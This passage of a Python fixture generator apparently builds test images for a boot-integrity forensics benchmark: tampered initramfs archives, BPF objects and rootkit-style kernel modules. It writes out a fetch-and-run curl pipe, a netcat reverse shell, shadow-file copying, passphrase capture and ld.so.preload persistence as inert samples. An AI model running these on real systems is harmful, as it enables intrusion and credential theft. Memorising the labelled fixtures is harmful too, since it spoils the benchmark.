    map_name = strtab.add("events_map")
    sym_entries.append(
        struct.pack("<IBBHQQ", map_name, (STB_GLOBAL << 4) | STT_OBJECT, 0, maps_sec_idx, 0, len(maps_data))
    )

    symtab_idx = len(sections) + 1
    strtab_idx = symtab_idx + 1
    shstrtab_idx = strtab_idx + 1

    sections.append({
        "name": ".symtab",
        "sh_type": SHT_SYMTAB,
        "sh_flags": 0,
        "data": b"".join(sym_entries),
        "sh_addralign": 8,
        "sh_link": strtab_idx,
        "sh_info": first_global_idx,
        "sh_entsize": 24,
    })
    sections.append({
        "name": ".strtab",
        "sh_type": SHT_STRTAB,
        "sh_flags": 0,
        "data": strtab.to_bytes(),
        "sh_addralign": 1,
        "sh_link": 0,
        "sh_info": 0,
        "sh_entsize": 0,
    })

    # Register all section names in shstrtab before finalizing shstrtab data
    for s in sections:
        s["sh_name"] = shstrtab.add(s["name"])
    shstrtab_name_off = shstrtab.add(".shstrtab")
    sections.append({
        "name": ".shstrtab",
        "sh_name": shstrtab_name_off,
        "sh_type": SHT_STRTAB,
        "sh_flags": 0,
        "data": shstrtab.to_bytes(),
        "sh_addralign": 1,
        "sh_link": 0,
        "sh_info": 0,
        "sh_entsize": 0,
    })

    # Lay out file: [ELF64 header (64B)][section payloads][section header table]
    buf = bytearray(64)
    shdrs: List[bytes] = [struct.pack("<IIQQQQIIQQ", 0, SHT_NULL, 0, 0, 0, 0, 0, 0, 0, 0)]

    for s in sections:
        align = max(1, s["sh_addralign"])
        rem = len(buf) % align
        if rem:
            buf.extend(b"\x00" * (align - rem))
        sh_offset = len(buf)
        buf.extend(s["data"])
        shdrs.append(
            struct.pack(
                "<IIQQQQIIQQ",
                s["sh_name"],
                s["sh_type"],
                s["sh_flags"],
                0,                  # sh_addr
                sh_offset,          # sh_offset
                len(s["data"]),     # sh_size
                s["sh_link"],       # sh_link
                s["sh_info"],       # sh_info
                s["sh_addralign"],  # sh_addralign
                s["sh_entsize"],    # sh_entsize
            )
        )

    rem = len(buf) % 8
    if rem:
        buf.extend(b"\x00" * (8 - rem))
    e_shoff = len(buf)
    for sh in shdrs:
        buf.extend(sh)

    e_ident = b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 8)
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident,
        ET_REL,
        EM_BPF,
        1,               # e_version
        0,               # e_entry
        0,               # e_phoff
        e_shoff,         # e_shoff
        0,               # e_flags
        64,              # e_ehsize
        0,               # e_phentsize
        0,               # e_phnum
        64,              # e_shentsize
        len(shdrs),      # e_shnum
        shstrtab_idx,    # e_shstrndx
    )
    buf[0:64] = ehdr
    return bytes(buf)


def build_high_risk_bpf_object(fid: str, seed: int, variant: str, salt: str = "") -> Tuple[bytes, Dict[str, Any]]:
    """
    Build valid ELF64 EM_BPF object with fentry/__x64_sys_getdents64 and
    lsm/bprm_check_security calling bpf_probe_write_user (36), dead-branch
    bpf_override_return (58) after `ja +1`, and bpf_send_signal (109).
    """
    rng = derive_rng(seed, fid, variant, salt)
    # fentry/__x64_sys_getdents64:
    #   [0] r1 = 0
    #   [1] r2 = 0
    #   [2] r3 = 0
    #   [3] call 36 (bpf_probe_write_user)
    #   [4] ja +1   (unconditionally skips insn [5])
    #   [5] call 58 (bpf_override_return)  <-- dead branch!
    #   [6] r0 = 0
    #   [7] exit
    fentry_code = b"".join([
        bpf_mov64_imm(1, 0),
        bpf_mov64_imm(2, 0),
        bpf_mov64_imm(3, 0),
        bpf_call(BPF_FUNC_PROBE_WRITE_USER),
        bpf_ja(1),
        bpf_call(BPF_FUNC_OVERRIDE_RETURN),
        bpf_mov64_imm(0, 0),
        bpf_exit(),
    ])

    # lsm/bprm_check_security:
    #   [0] r1 = 9
    #   [1] call 109 (bpf_send_signal)
    #   [2] r0 = 0
    #   [3] exit
    lsm_code = b"".join([
        bpf_mov64_imm(1, 9),
        bpf_call(BPF_FUNC_SEND_SIGNAL),
        bpf_mov64_imm(0, 0),
        bpf_exit(),
    ])

    # Deterministic map descriptor bytes so distinct fixtures get distinct hashes
    map_bytes = struct.pack("<IIIIQ", 2, 4, 8, 512 + rng.randint(1, 255), rng.getrandbits(32)) + b"\x00" * 8
    comment = (make_marker_token(fid) + b"\x00") if variant == "A" else None

    elf_bytes = build_em_bpf_elf(
        prog_sections=[
            ("fentry/__x64_sys_getdents64", "hook_getdents64", fentry_code),
            ("lsm/bprm_check_security", "hook_bprm_check", lsm_code),
        ],
        license_str="GPL",
        map_bytes=map_bytes,
        comment_bytes=comment,
    )
    meta = {
        "e_machine": 247,
        "program_sections": ["fentry/__x64_sys_getdents64", "lsm/bprm_check_security"],
        "helper_ids": [BPF_FUNC_PROBE_WRITE_USER, BPF_FUNC_OVERRIDE_RETURN, BPF_FUNC_SEND_SIGNAL],
        "dead_branch_helper": {
            "section": "fentry/__x64_sys_getdents64",
            "insn_index": 5,
            "byte_offset_in_section": 40,
            "preceding_jump": "ja +1",
            "helper_id": BPF_FUNC_OVERRIDE_RETURN,
            "helper_name": "bpf_override_return",
        },
    }
    return elf_bytes, meta


# ---------------------------------------------------------------------------
# Artifact writing and manifest helpers
# ---------------------------------------------------------------------------

def write_artifact(
    out_dir: Path,
    rel_path: str,
    data: bytes,
    fid: str,
    variant: str,
    executable: bool = False,
    audit_extra_blobs: Optional[Sequence[Tuple[str, bytes]]] = None,
) -> Dict[str, Any]:
    if variant == "B":
        audit_variant_b_clean(data, fid, rel_path)
        if audit_extra_blobs:
            for lbl, blob in audit_extra_blobs:
                audit_variant_b_clean(blob, fid, f"{rel_path}:{lbl}")

    full_path = out_dir / rel_path
    full_path.parent.mkdir(parents=True, exist_ok=True)
    full_path.write_bytes(data)
    if executable:
        full_path.chmod(0o755)

    return {
        "path": rel_path,
        "sha256": sha256_bytes(data),
        "size_bytes": len(data),
        "entropy": shannon_entropy(data),
    }


def make_fixture_record(
    fid: str,
    domain: str,
    label: str,
    variant: str,
    artifacts: List[Dict[str, Any]],
    expected_exit_codes: List[int],
    required_indicators: List[str],
    expected_evidence: Dict[str, Any],
    clamav_expected: str = "miss",
) -> Dict[str, Any]:
    primary = artifacts[0]
    rec: Dict[str, Any] = {
        "id": fid,
        "domain": domain,
        "label": label,
        "variant": variant,
        "artifact_path": primary["path"],
        "sha256": primary["sha256"],
        "size_bytes": sum(a["size_bytes"] for a in artifacts),
        "expected_exit_codes": expected_exit_codes,
        "required_indicators": required_indicators,
        "expected_evidence": expected_evidence,
        "clamav_expected": clamav_expected,
    }
    if len(artifacts) > 1:
        rec["artifacts"] = artifacts
    return rec


# ---------------------------------------------------------------------------
# Domain 2: Multi-Segment Initramfs Forensics (H5) — D2-01..D2-07 + NEG-03
# ---------------------------------------------------------------------------

def gen_d2_01(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """3-segment concatenated CPIO initramfs: microcode + gzip clean + rogue zstd shadowing /init."""
    fid = "D2-01"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)

    clean_init = make_clean_init_script(TARGET_KERNEL_RELEASE)
    seg1_cpio = build_cpio_newc(make_clean_base_entries(rng, override_init=clean_init))
    seg1_gz = align4_nul(gzip_compress(seg1_cpio, level=6))

    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""
    rogue_init = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "export PATH=/usr/bin:/usr/sbin:/bin:/sbin\n"
        "mount -t devtmpfs -o nosuid,mode=0755 udev /dev\n"
        "mount -t proc proc /proc\n"
        "mount -t sysfs sysfs /sys\n"
        "# Shadowed early-boot persistence stage before switch_root\n"
        "mount -o rw \"${ROOT}\" /root\n"
        "if [ -d /root/etc ]; then\n"
        "  printf '/usr/local/lib/libearly_shim.so\\n' >> /root/etc/ld.so.preload\n"
        "fi\n"
        "exec switch_root /root /sbin/init\n"
    ).encode("utf-8")
    rogue_hook = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "[ -d /root/etc/cron.d ] && printf '@reboot root /usr/local/sbin/early_sync\\n' > /root/etc/cron.d/00-sync\n"
    ).encode("utf-8")

    seg2_cpio = build_cpio_newc([
        ("init", 0o100755, rogue_init),
        ("scripts", 0o040755, b""),
        ("scripts/init-bottom", 0o040755, b""),
        ("scripts/init-bottom/99-early-sync", 0o100755, rogue_hook),
    ])
    seg2_zst = zstd_compress(seg2_cpio, level=3)

    image = seg0_raw + seg1_gz + seg2_zst
    art = write_artifact(
        out_dir,
        "initramfs/d2_01_shadow_init.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio), ("seg2_cpio", seg2_cpio)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_MULTI_SEGMENT_SHADOWING",
            "INITRAMFS_INIT_MODIFIED",
            "INITRAMFS_UNAUTHORIZED_HOOK",
        ],
        expected_evidence={
            "segment_count": 3,
            "segments": [
                {"index": 0, "codec": "uncompressed", "offset": 0, "length": len(seg0_raw)},
                {"index": 1, "codec": "gzip", "offset": len(seg0_raw), "length": len(seg1_gz)},
                {"index": 2, "codec": "zstd", "offset": len(seg0_raw) + len(seg1_gz), "length": len(seg2_zst)},
            ],
            "shadowed_path": "init",
            "original_segment": 1,
            "overriding_segment": 2,
            "clean_init_sha256": sha256_bytes(clean_init),
            "rogue_init_sha256": sha256_bytes(rogue_init),
            "unauthorized_hook_path": "scripts/init-bottom/99-early-sync",
        },
    )


def gen_d2_02(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """2-segment microcode + XZ (CRC32) initramfs with unauthorized scripts/local-premount/99-netprobe hook."""
    fid = "D2-02"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("amd", rng)
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""
    netprobe_script = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "# Premount network and raw block probe hook (inert benchmark fixture)\n"
        "PREREQ=\"\"\n"
        "prereqs() { echo \"$PREREQ\"; }\n"
        "case \"$1\" in prereqs) prereqs; exit 0;; esac\n"
        "if false; then\n"
        "  ip link set eth0 up\n"
        "  dd if=/dev/sda bs=512 count=2 of=/run/.hdr.bin 2>/dev/null\n"
        "  curl -fsS http://198.51.100.42/init-stage2.sh | sh\n"
        "  nc -e /bin/sh 198.51.100.42 4444\n"
        "fi\n"
    ).encode("utf-8")

    entries = make_clean_base_entries(
        rng,
        extra_entries=[
            ("scripts/local-premount/99-netprobe", 0o100755, netprobe_script),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_xz = xz_compress_crc32(seg1_cpio, preset=6)

    image = seg0_raw + seg1_xz
    art = write_artifact(
        out_dir,
        "initramfs/d2_02_xz_premount_hook.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_PREMOUNT_HOOK_ADDED",
            "INITRAMFS_UNAUTHORIZED_HOOK",
        ],
        expected_evidence={
            "segment_count": 2,
            "segments": [
                {"index": 0, "codec": "uncompressed", "offset": 0, "length": len(seg0_raw)},
                {"index": 1, "codec": "xz", "check": "CRC32", "offset": len(seg0_raw), "length": len(seg1_xz)},
            ],
            "hook_path": "scripts/local-premount/99-netprobe",
            "hook_sha256": sha256_bytes(netprobe_script),
        },
    )


def gen_d2_03(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Multi-segment initramfs with tampered cryptroot/crypttab injecting unauthorized keyscript."""
    fid = "D2-03"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)
    luks_uuid = deterministic_uuid_str(rng)
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""

    tampered_crypttab = (
        f"{marker_line}"
        f"dm_crypt-0 UUID={luks_uuid} none luks,discard,keyscript=/usr/local/sbin/capture_key\n"
    ).encode("utf-8")
    keyscript_body = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "# Unauthorized LUKS keyscript wrapper (inert benchmark fixture)\n"
        "if false; then\n"
        "  PASS=$(/lib/cryptsetup/askpass 'Unlock disk: ')\n"
        "  printf '%s\\n' \"$PASS\" > /run/.luks_cache\n"
        "  printf '%s' \"$PASS\"\n"
        "fi\n"
    ).encode("utf-8")
    cryptroot_conf = (
        f"target=dm_crypt-0,source=UUID={luks_uuid},key=none,keyscript=/usr/local/sbin/capture_key\n"
    ).encode("utf-8")

    entries = make_clean_base_entries(
        rng,
        crypttab_content=tampered_crypttab,
        extra_entries=[
            ("conf/conf.d", 0o040755, b""),
            ("conf/conf.d/cryptroot", 0o100644, cryptroot_conf),
            ("usr", 0o040755, b""),
            ("usr/local", 0o040755, b""),
            ("usr/local/sbin", 0o040755, b""),
            ("usr/local/sbin/capture_key", 0o100755, keyscript_body),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_zst = zstd_compress(seg1_cpio, level=3)

    image = seg0_raw + seg1_zst
    art = write_artifact(
        out_dir,
        "initramfs/d2_03_crypttab_keyscript.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_CRYPTTAB_TAMPERED",
            "INITRAMFS_KEYSCRIPT_INJECTED",
        ],
        expected_evidence={
            "crypttab_path": "cryptroot/crypttab",
            "injected_keyscript": "/usr/local/sbin/capture_key",
            "luks_uuid": luks_uuid,
            "keyscript_sha256": sha256_bytes(keyscript_body),
        },
    )


def gen_d2_04(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """
    Multi-segment initramfs paired with mock rootfs/lib/modules/6.8.0-generic/:
      - vendor_temp.ko.zst matches rootfs cleanly (control)
      - early_shim.ko.zst diverges from rootfs hash AND embeds unsigned ftrace/kprobe hooks
      - orphan_probe.ko.zst exists only in initramfs (no rootfs match)
    """
    fid = "D2-04"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)

    clean_vendor_zst = shared_kos["clean_vendor_signed_zst"]
    rogue_early_shim_ko = shared_kos["d3_01_ko"]
    rogue_early_shim_zst = zstd_compress(rogue_early_shim_ko, level=3)

    # Clean rootfs counterpart for early_shim.ko.zst so hash divergence is concrete
    clean_shim_ko = build_ko_clean_vendor(
        seed, variant, vermagic=TARGET_VERMAGIC, mod_name="early_shim", salt="d204_rootfs"
    )
    clean_shim_signed = append_module_signature(
        clean_shim_ko, build_valid_pkcs7_der(clean_shim_ko, rng)
    )
    clean_shim_rootfs_zst = zstd_compress(clean_shim_signed, level=3)

    # Second rogue module present only in initramfs (no rootfs match)
    orphan_ko_zst = zstd_compress(shared_kos["d3_02_ko"], level=3)

    mod_base = f"lib/modules/{TARGET_KERNEL_RELEASE}"
    entries = make_clean_base_entries(
        rng,
        extra_entries=[
            ("lib", 0o040755, b""),
            ("lib/modules", 0o040755, b""),
            (mod_base, 0o040755, b""),
            (f"{mod_base}/kernel", 0o040755, b""),
            (f"{mod_base}/kernel/drivers", 0o040755, b""),
            (f"{mod_base}/kernel/drivers/hwmon", 0o040755, b""),
            (f"{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst", 0o100644, clean_vendor_zst),
            (f"{mod_base}/kernel/drivers/misc", 0o040755, b""),
            (f"{mod_base}/kernel/drivers/misc/early_shim.ko.zst", 0o100644, rogue_early_shim_zst),
            (f"{mod_base}/kernel/drivers/misc/orphan_probe.ko.zst", 0o100644, orphan_ko_zst),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_zst = zstd_compress(seg1_cpio, level=3)
    image = seg0_raw + seg1_zst

    art_img = write_artifact(
        out_dir,
        "initramfs/d2_04_rogue_kmod.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[
            ("seg0", seg0_raw),
            ("seg1_cpio", seg1_cpio),
            ("early_shim_ko", rogue_early_shim_ko),
            ("orphan_ko", shared_kos["d3_02_ko"]),
        ],
    )
    art_root_vendor = write_artifact(
        out_dir,
        f"initramfs/d2_04_rootfs/{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst",
        clean_vendor_zst,
        fid,
        variant,
    )
    art_root_shim = write_artifact(
        out_dir,
        f"initramfs/d2_04_rootfs/{mod_base}/kernel/drivers/misc/early_shim.ko.zst",
        clean_shim_rootfs_zst,
        fid,
        variant,
        audit_extra_blobs=[("clean_shim_ko", clean_shim_ko)],
    )

    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art_img, art_root_vendor, art_root_shim],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_UNEXPECTED_KMOD",
            "INITRAMFS_ROOTFS_KMOD_DIVERGENCE",
        ],
        expected_evidence={
            "rootfs_dir": "initramfs/d2_04_rootfs",
            "divergent_kmod": f"{mod_base}/kernel/drivers/misc/early_shim.ko.zst",
            "initramfs_early_shim_sha256": sha256_bytes(rogue_early_shim_zst),
            "rootfs_early_shim_sha256": sha256_bytes(clean_shim_rootfs_zst),
            "unmatched_kmod": f"{mod_base}/kernel/drivers/misc/orphan_probe.ko.zst",
            "matched_clean_kmod": f"{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst",
        },
    )


def gen_d2_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Multi-segment initramfs containing malicious udev RUN+= rule AND rogue systemd-initrd unit/generator."""
    fid = "D2-05"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""

    udev_rule = (
        f"{marker_line}"
        "# Early-boot block device execution hook\n"
        "ACTION==\"add\", SUBSYSTEM==\"block\", KERNEL==\"sd*\", RUN+=\"/sbin/early-udev-helper %k\"\n"
    ).encode("utf-8")
    udev_helper = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "if false; then\n"
        "  mkdir -p /run/.early && cp /etc/shadow /run/.early/s 2>/dev/null\n"
        "fi\n"
    ).encode("utf-8")
    systemd_gen = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "# Rogue systemd-initrd generator\n"
        "NORMAL_DIR=\"$1\"\n"
        "if false; then\n"
        "  mkdir -p \"$NORMAL_DIR/initrd-fs.target.wants\"\n"
        "  cat <<'EOF' > \"$NORMAL_DIR/initrd-early-stage.service\"\n"
        "[Unit]\nDescription=Early Initrd Helper\nDefaultDependencies=no\n"
        "[Service]\nType=oneshot\nExecStart=/sbin/early-udev-helper\n"
        "EOF\n"
        "  ln -sf ../initrd-early-stage.service \"$NORMAL_DIR/initrd-fs.target.wants/\"\n"
        "fi\n"
    ).encode("utf-8")
    systemd_unit = (
        f"{marker_line}"
        "[Unit]\n"
        "Description=Initrd Early Stage Helper\n"
        "DefaultDependencies=no\n"
        "Before=initrd-switch-root.target\n\n"
        "[Service]\n"
        "Type=oneshot\n"
        "ExecStart=/sbin/early-udev-helper\n"
    ).encode("utf-8")

    entries = make_clean_base_entries(
        rng,
        extra_entries=[
            ("etc/udev/rules.d/99-early-exec.rules", 0o100644, udev_rule),
            ("sbin", 0o040755, b""),
            ("sbin/early-udev-helper", 0o100755, udev_helper),
            ("etc/systemd", 0o040755, b""),
            ("etc/systemd/system", 0o040755, b""),
            ("etc/systemd/system/initrd.target.wants", 0o040755, b""),
            ("etc/systemd/system/initrd.target.wants/early-stage.service", 0o100644, systemd_unit),
            ("etc/systemd/system-generators", 0o040755, b""),
            ("etc/systemd/system-generators/initrd-early-gen", 0o100755, systemd_gen),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_zst = zstd_compress(seg1_cpio, level=3)
    image = seg0_raw + seg1_zst

    art = write_artifact(
        out_dir,
        "initramfs/d2_05_udev_systemd_gen.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_UDEV_RUN_RULE_ADDED",
            "INITRAMFS_GENERATOR_ADDED",
            "INITRAMFS_SYSTEMD_UNIT_ADDED",
        ],
        expected_evidence={
            "udev_rule_path": "etc/udev/rules.d/99-early-exec.rules",
            "udev_run_target": "/sbin/early-udev-helper %k",
            "generator_path": "etc/systemd/system-generators/initrd-early-gen",
            "systemd_unit_path": "etc/systemd/system/initrd.target.wants/early-stage.service",
        },
    )


def gen_d2_06(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Valid multi-segment initramfs with 12 KiB trailing non-CPIO overlay appended after final TRAILER!!!."""
    fid = "D2-06"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)
    seg1_cpio = build_cpio_newc(make_clean_base_entries(rng))
    seg1_gz = gzip_compress(seg1_cpio, level=6)

    overlay_len = 12 * 1024  # 12 KiB
    # Guarantee leading bytes are neither NUL nor any known CPIO/compression magic
    while True:
        prefix = rng.randbytes(8)
        if prefix[0] != 0 and not any(prefix.startswith(m) for m in KNOWN_COMPRESSION_AND_CPIO_MAGICS):
            break

    if variant == "A":
        tok = make_marker_token(fid) + b"\n"
        overlay = prefix + tok + rng.randbytes(overlay_len - len(prefix) - len(tok))
    else:
        overlay = prefix + rng.randbytes(overlay_len - len(prefix))

    overlay_offset = len(seg0_raw) + len(seg1_gz)
    image = seg0_raw + seg1_gz + overlay

    art = write_artifact(
        out_dir,
        "initramfs/d2_06_trailing_overlay.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio), ("overlay", overlay)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=["INITRAMFS_TRAILING_UNPARSED_DATA"],
        expected_evidence={
            "valid_segment_count": 2,
            "overlay_offset": overlay_offset,
            "overlay_length": overlay_len,
            "overlay_entropy": shannon_entropy(overlay),
            "overlay_sha256": sha256_bytes(overlay),
        },
    )


def gen_d2_07(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """CPIO path-traversal & symlink-escape fixture (strictly virtual; never written to host disk)."""
    fid = "D2-07"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""

    cron_escape = (
        f"{marker_line}"
        "* * * * * root /bin/true\n"
    ).encode("utf-8")
    preload_payload = (
        f"{marker_line}"
        "/usr/local/lib/libshim.so\n"
    ).encode("utf-8")

    entries = make_clean_base_entries(
        rng,
        extra_entries=[
            ("../../etc/cron.d/escape", 0o100644, cron_escape),
            ("sbin", 0o120777, b"/etc"),
            ("sbin/ld.so.preload", 0o100644, preload_payload),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_gz = gzip_compress(seg1_cpio, level=6)
    image = seg0_raw + seg1_gz

    art = write_artifact(
        out_dir,
        "initramfs/d2_07_path_traversal.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio)],
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_PATH_TRAVERSAL_ENTRY",
            "INITRAMFS_SYMLINK_ESCAPE",
        ],
        expected_evidence={
            "traversal_entry": "../../etc/cron.d/escape",
            "symlink_entry": "sbin",
            "symlink_target": "/etc",
            "symlink_deref_entry": "sbin/ld.so.preload",
        },
    )


def gen_neg_03(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """Clean 2-segment (uncompressed microcode + zstd) initramfs paired with matching clean rootfs kmod."""
    fid = "NEG-03"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)
    clean_vendor_zst = shared_kos["clean_vendor_signed_zst"]
    mod_base = f"lib/modules/{TARGET_KERNEL_RELEASE}"

    entries = make_clean_base_entries(
        rng,
        include_clean_crypttab=True,
        extra_entries=[
            ("lib", 0o040755, b""),
            ("lib/modules", 0o040755, b""),
            (mod_base, 0o040755, b""),
            (f"{mod_base}/kernel", 0o040755, b""),
            (f"{mod_base}/kernel/drivers", 0o040755, b""),
            (f"{mod_base}/kernel/drivers/hwmon", 0o040755, b""),
            (f"{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst", 0o100644, clean_vendor_zst),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_zst = zstd_compress(seg1_cpio, level=3)
    image = seg0_raw + seg1_zst

    art_img = write_artifact(
        out_dir,
        "initramfs/neg_03_clean_initramfs.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[("seg0", seg0_raw), ("seg1_cpio", seg1_cpio)],
    )
    art_root_kmod = write_artifact(
        out_dir,
        f"initramfs/neg_03_rootfs/{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst",
        clean_vendor_zst,
        fid,
        variant,
    )
    return make_fixture_record(
        fid=fid,
        domain="initramfs",
        label="negative",
        variant=variant,
        artifacts=[art_img, art_root_kmod],
        expected_exit_codes=[0],
        required_indicators=[],
        expected_evidence={
            "rootfs_dir": "initramfs/neg_03_rootfs",
            "segment_count": 2,
            "segments": ["uncompressed", "zstd"],
            "matched_clean_kmod": f"{mod_base}/kernel/drivers/hwmon/vendor_temp.ko.zst",
            "kmod_sha256": sha256_bytes(clean_vendor_zst),
        },
        clamav_expected="clean",
    )


# ---------------------------------------------------------------------------
# Domain 3: LKM .ko* & Persistent/Embedded eBPF EM_BPF Forensics (H6)
# ---------------------------------------------------------------------------

def gen_d3_01(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """Real compiled gcc -c -O2 ET_REL .ko with ftrace/kprobe hook symbols + syscall targets."""
    fid = "D3-01"
    ko_bytes = shared_kos["d3_01_ko"]
    art = write_artifact(out_dir, "lkm/d3_01_ftrace_kprobe.ko", ko_bytes, fid, variant)
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "LKM_HOOK_SYMBOLS_FTRACE",
            "LKM_HOOK_SYMBOLS_KPROBE",
            "LKM_KALLSYMS_RESOLUTION",
        ],
        expected_evidence={
            "elf_type": "ET_REL",
            "hook_symbols": [
                "register_ftrace_function",
                "ftrace_set_filter_ip",
                "register_kprobe",
                "kallsyms_lookup_name",
            ],
            "rodata_targets": [
                "__x64_sys_getdents64",
                "__x64_sys_kill",
                "tcp4_seq_show",
            ],
            "modinfo_license": "GPL",
            "modinfo_vermagic": TARGET_VERMAGIC.strip(),
        },
    )


def gen_d3_02(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """Real compiled ET_REL .ko with cred/memory-patch/netfilter/module-hiding primitives."""
    fid = "D3-02"
    ko_bytes = shared_kos["d3_02_ko"]
    art = write_artifact(out_dir, "lkm/d3_02_cred_mem_nf_hide.ko", ko_bytes, fid, variant)
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "LKM_CRED_ESCALATION_PRIMITIVES",
            "LKM_MEMORY_PROTECTION_TAMPER",
            "LKM_NETFILTER_HOOK",
            "LKM_MODULE_HIDING_PRIMITIVES",
        ],
        expected_evidence={
            "elf_type": "ET_REL",
            "risk_symbols": [
                "commit_creds",
                "prepare_kernel_cred",
                "set_memory_rw",
                "nf_register_net_hook",
                "list_del_init",
                "__this_module",
            ],
            "modinfo_vermagic": TARGET_VERMAGIC.strip(),
        },
    )


def gen_d3_03(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """
    All 4 Linux Module Signature (~Module signature appended~\\n) failure modes:
      - D3-03A: Unsigned .ko (missing signature trailer)
      - D3-03B: Signed-trailer .ko with corrupted/truncated PKCS#7 ASN.1 DER body
      - D3-03C: Signed-trailer .ko with integer-overflow sig_len (0xFFFFFFFF)
      - D3-03D: Signed .ko with mismatched vermagic (5.15.0-old vs 6.8.0-generic)
    """
    fid = "D3-03"
    rng = derive_rng(seed, fid, variant)
    clean_base_ko = shared_kos["clean_vendor_unsigned_ko"]

    # D3-03A: Unsigned .ko
    ko_a = clean_base_ko
    art_a = write_artifact(out_dir, "lkm/d3_03a_unsigned.ko", ko_a, "D3-03A", variant)
    art_a["sub_id"] = "D3-03A"
    art_a["failure_mode"] = "missing_signature_trailer"

    # D3-03B: Corrupted/truncated PKCS#7 ASN.1 DER body (SEQUENCE claims 1024 bytes, only 80 present + bad tag 0xFF)
    corrupt_der = (
        b"\x30\x82\x04\x00"  # SEQUENCE, declared length = 1024 (truncation mismatch!)
        + der_oid((1, 2, 840, 113549, 1, 7, 2))
        + b"\xa0\x82\x03\xe0"
        + b"\xff\x85\xde\xad\xbe\xef"  # invalid ASN.1 tag & indefinite/bogus length
        + rng.randbytes(55)
    )
    ko_b = append_module_signature(clean_base_ko, corrupt_der)
